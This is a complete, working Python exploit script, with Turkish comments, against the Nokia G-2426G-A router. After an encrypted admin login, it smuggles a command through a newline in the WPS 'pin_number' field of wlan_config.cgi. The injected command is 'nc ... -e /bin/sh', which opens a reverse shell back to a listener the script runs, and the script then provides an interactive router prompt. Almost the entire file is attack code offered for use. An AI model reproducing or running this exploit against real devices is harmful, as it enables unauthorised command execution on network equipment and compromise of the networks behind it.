#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
# Copyright (c) 2026 [Adın veya GitHub Kullanıcı Adın]
#
# Permission is hereby granted, free of charge, to any person obtaining a copy
# of this software and associated documentation files (the "Software"), to deal
# in the Software without restriction, including without limitation the rights
# to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
# copies of the Software, and to permit persons to whom the Software is
# furnished to do so, subject to the following conditions:
#
# The above copyright notice and this permission notice shall be included in all
# copies or substantial portions of the Software.
#
# THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
# IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
# FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
# AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
# LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
# OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
# SOFTWARE.
"""Nokia G-2426G-A (IJKI11) uzerinde appService yetkisiyle komut calistirir.

Bagimliliklar: Python 3, requests, cryptography, pycryptodome.
"""

import argparse
import base64
import os
import re
import select
import socket
import sys
import threading
from urllib.parse import urlencode

import requests
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad


def esc(value):
    return value.replace("+", "-").replace("/", "_").replace("=", ".")


def unesc(value):
    return value.replace("-", "+").replace("_", "/").replace(".", "=")


def encrypt_post(public_key_pem, plaintext):
    key = os.urandom(16)
    iv = os.urandom(16)
    ciphertext = AES.new(key, AES.MODE_CBC, iv).encrypt(pad(plaintext.encode(), 16))
    aes_info = base64.b64encode(key).decode() + " " + base64.b64encode(iv).decode()
    public_key = serialization.load_pem_public_key(public_key_pem.encode())
    encrypted_key = public_key.encrypt(aes_info.encode(), padding.PKCS1v15())
    body = (
        "encrypted=1&ct="
        + esc(base64.b64encode(ciphertext).decode().rstrip("="))
        + "&ck="
        + esc(base64.b64encode(encrypted_key).decode())
    )
    return body, key, iv


class Client:
    def __init__(self, base_url):
        self.base_url = base_url.rstrip("/")
        self.session = requests.Session()
        self.key = None
        self.iv = None
        self.token = None
        self.pubkey = None

    def login(self, username, password):
        page = self.session.get(self.base_url + "/", timeout=15).text
        nonce = re.search(r'var nonce\s*=\s*"([^"]*)"', page).group(1)
        csrf = re.search(r'var token\s*=\s*"([^"]*)"', page).group(1)
        public_key = re.search(r"var pubkey = '(.*?)';", page, re.S).group(1)
        public_key = public_key.replace("\\\n", "\n").replace("\\", "")
        plaintext = "&username=%s&password=%s&csrf_token=%s&nonce=%s&enckey=%s&enciv=%s" % (
            username, password, csrf, nonce,
            esc(base64.b64encode(os.urandom(16)).decode()), "",
        )
        body, self.key, self.iv = encrypt_post(public_key, plaintext)
        response = self.session.post(
            self.base_url + "/login.cgi", data=body,
            headers={"Content-Type": "application/x-www-form-urlencoded"}, timeout=15,
        )
        if response.status_code != 299:
            raise RuntimeError("Yonetici girisi basarisiz: HTTP %s" % response.status_code)

    def decrypt(self, text):
        stripped = text.strip()
        if not stripped:
            return stripped
        for convert in (lambda value: value, unesc):
            try:
                raw = base64.b64decode(convert(stripped), validate=True)
                if len(raw) >= 16 and len(raw) % 16 == 0:
                    return unpad(AES.new(self.key, AES.MODE_CBC, self.iv).decrypt(raw), 16).decode(
                        "utf-8", "replace"
                    )
            except Exception:
                pass
        return text

    def init_crypto(self):
        page = self.session.get(self.base_url + "/user_glb.cgi", timeout=20).text
        page = self.decrypt(page)
        token_match = (
            re.search(r'name=["\']csrf_token["\']\s+value=["\']([^"\']+)', page)
            or re.search(r'csrf_token["\']?\s*[:=]\s*["\']([^"\']+)', page)
            or re.search(r"var\s+token\s*=\s*[\"']([^\"']+)", page)
        )
        pubkey_match = re.search(r"var\s+pubkey\s*=\s*'(.*?)';", page, re.S)
        if not token_match or not pubkey_match:
            raise RuntimeError("Sayfa CSRF/AES bilgileri alinamadi.")
        self.token = token_match.group(1)
        self.pubkey = pubkey_match.group(1).replace("\\\n", "\n").replace("\\", "")

    def run_payload(self, payload):
        data = {"wl_id": "1", "pin_number": "1234\n" + payload + "\n", "pin_mode": "sta_pin"}
        data.setdefault("csrf_token", self.token)
        body, _, _ = encrypt_post(self.pubkey, urlencode(data))
        return self.session.post(
            self.base_url + "/wlan_config.cgi?sta_pin", data=body,
            headers={"Content-Type": "application/x-www-form-urlencoded"}, timeout=30,
        )


def open_shell(client, router_host, callback_port):
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        probe.connect((router_host, 80))
        callback_ip = probe.getsockname()[0]
    finally:
        probe.close()

    listener = socket.socket()
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind(("0.0.0.0", callback_port))
    listener.listen(1)
    listener.settimeout(40)
    worker_error = []

    def start_shell():
        try:
            client.run_payload(f"nc {callback_ip} {callback_port} -e /bin/sh")
        except Exception as exc:
            if "ReadTimeout" not in type(exc).__name__:
                worker_error.append(exc)

    worker = threading.Thread(target=start_shell, daemon=True)
    worker.start()
    try:
        connection, address = listener.accept()
        print(f"[+] Shell baglantisi kuruldu: {address[0]} (appService)", flush=True)
        return listener, worker, worker_error, connection
    except Exception:
        listener.close()
        worker.join(timeout=1)
        raise


def run_once(connection, command):
    connection.settimeout(20)
    connection.sendall(command.encode() + b"\nexit\n")
    chunks = []
    while True:
        try:
            chunk = connection.recv(65536)
        except socket.timeout:
            break
        if not chunk:
            break
        chunks.append(chunk)
    data = b"".join(chunks)
    print(data.decode("utf-8", "replace"), end="")


def run_interactive(connection):
    print("[*] Komutlari yazin. Cikmak icin exit veya Ctrl+D kullanin.", flush=True)
    print("router> ", end="", flush=True)
    while True:
        try:
            line = input()
        except (EOFError, KeyboardInterrupt):
            line = "exit"
        connection.sendall(line.encode() + b"\n")
        if line.strip() in ("exit", "quit", "logout"):
            break

        # Komutun ciktisini bekle; cikti duruldugunda prompt'u hemen goster.
        while True:
            try:
                readable, _, _ = select.select([connection], [], [], 0.4)
                if not readable:
                    break
                data = connection.recv(65536)
                if not data:
                    print("\n[+] Shell kapandi.", flush=True)
                    return
                print(data.decode("utf-8", "replace"), end="", flush=True)
            except (OSError, ValueError) as exc:
                print(f"\n[+] Shell kapandi: {exc}", flush=True)
                return
        print("router> ", end="", flush=True)


def parse_args():
    parser = argparse.ArgumentParser(description="Nokia router uzerinde appService shell'i acar.")
    parser.add_argument("--host", default="192.168.1.1", help="Router IP adresi")
    parser.add_argument("--admin-user", default="admin", help="Yonetici kullanici adi")
    parser.add_argument("--admin-password", required=True, help="Mevcut yonetici parolasi")
    parser.add_argument("--command", help="Tek komut calistirip cik (orn: 'id; uname -a')")
    parser.add_argument("--port", type=int, default=4444, help="Yerel geri baglanti portu (varsayilan: 4444)")
    return parser.parse_args()


def main():
    args = parse_args()
    if not (1 <= args.port <= 65535):
        raise SystemExit("Gecersiz port.")
    client = Client("http://" + args.host)
    client.login(args.admin_user, args.admin_password)
    client.init_crypto()
    listener, worker, worker_error, connection = open_shell(client, args.host, args.port)
    try:
        if args.command:
            run_once(connection, args.command)
        else:
            run_interactive(connection)
    finally:
        try:
            connection.close()
        except OSError:
            pass
        listener.close()
        worker.join(timeout=5)
    if worker_error:
        raise worker_error[0]


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        raise SystemExit("Iptal edildi.")
    except Exception as exc:
        raise SystemExit(f"[-] Hata: {type(exc).__name__}: {exc}")
